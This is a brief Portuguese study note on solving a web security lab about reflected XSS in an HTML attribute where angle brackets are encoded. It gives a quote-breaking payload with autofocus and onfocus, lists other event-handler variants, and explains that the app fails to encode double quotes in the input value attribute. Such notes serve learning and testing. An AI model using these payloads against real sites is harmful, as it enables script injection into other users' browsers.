Reflected XSS into attribute with angle brackets HTML-encoded

## Payload
" autofocus onfocus="alert(1)

## Ideia
<> Estava sendo encodado, então seria preciso fazer o disparo sem usar tags
Quando isso acontece, há a necessidade de testar injeção eventos como
1. " onmouseover="alert(1)
2. " oninput="alert(1)
3. " onclick="alert(1)
4. " onblur="alert(1)

## Por que funciona?
A aplicação está aplicando HTML encoding de forma inconsistente: 
No contexto do `<h1>` (corpo do HTML): codifica `"`, `'`, `<`, `>`
No contexto do <input value="..."> (atributo HTML): codifica apenas `<` e `>`, mas não codifica "
